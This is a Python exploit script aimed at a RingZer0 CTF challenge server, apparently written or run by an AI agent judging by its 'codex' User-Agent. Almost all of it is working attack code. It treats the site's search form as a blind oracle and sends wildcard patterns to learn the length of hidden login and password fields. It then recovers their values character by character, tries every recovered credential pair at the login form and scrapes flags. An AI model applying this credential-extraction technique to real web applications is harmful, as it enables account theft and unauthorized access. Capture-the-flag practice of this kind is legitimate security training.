#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"
ALPHABET = string.ascii_lowercase + string.ascii_uppercase + string.digits + "_-{}!@#$^&*().,:;?/+= "


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post(data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer2-substring/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("utf-8", errors="replace")


def names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def detail(row_id):
    req = urllib.request.Request(BASE + "?" + urllib.parse.urlencode({"id": str(row_id)}), headers={"User-Agent": "codex-farmer2-substring/1.0"})
    with urllib.request.urlopen(req, timeout=10) as r:
        return clean(r.read().decode("utf-8", errors="replace"))


def get_org(row_id):
    text = detail(row_id)
    # Detail starts with the organization title before "Name:".
    m = re.search(r"Sign in ([^:]+?) Name:", text)
    if not m:
        raise RuntimeError(f"could not parse org for {row_id}: {text[:200]}")
    return m.group(1).strip()


def oracle(org, field, pattern):
    text = post({"search": "search", field: pattern})
    ns = names(text)
    return org in ns


def max_len(org, field, limit=80):
    best = 0
    for n in range(1, limit + 1):
        if oracle(org, field, "_" * n):
            best = n
        else:
            return best
    return best


def recover(org, field, length):
    current = {""}
    for size in range(1, length + 1):
        nxt = set()
        for prefix in current:
            for ch in ALPHABET:
                candidate = prefix + ch
                if oracle(org, field, candidate):
                    nxt.add(candidate)
        # Keep only strings that are not contained in another candidate at same length.
        current = nxt
        print(f"{org} {field} substr_len={size} candidates={len(current)} sample={sorted(list(current))[:8]}", flush=True)
        if not current:
            break
        # Avoid combinatorial blowup by retaining likely full-string paths. For random credentials,
        # all length-k substrings are few; if many, continue from suffixes that can extend.
        if len(current) > 2000:
            current = set(sorted(current)[:2000])
        time.sleep(0.02)
    return sorted(current)


def login(login_value, password_value):
    data = {"login": "login", "user##login": login_value, "user##password": password_value}
    text = post(data)
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return "Invalid credentials" not in c, flags, c[:1000]


def main():
    row_ids = list(range(2, 22))
    if len(sys.argv) > 1:
        row_ids = [int(x) for x in sys.argv[1:]]
    for row_id in row_ids:
        org = get_org(row_id)
        print(f"\n=== row={row_id} org={org}")
        recovered = {}
        for field in ["user##login", "user##password"]:
            length = max_len(org, field)
            print(f"{org} {field} max_len={length}")
            vals = recover(org, field, length)
            recovered[field] = vals
            print(f"{org} {field} recovered={vals}")
        for login_value in recovered["user##login"]:
            for password_value in recovered["user##password"]:
                ok, flags, snippet = login(login_value, password_value)
                if ok or flags:
                    print(f"LOGIN row={row_id} login={login_value!r} password={password_value!r} ok={ok} flags={flags}")
                    print(snippet)


if __name__ == "__main__":
    main()
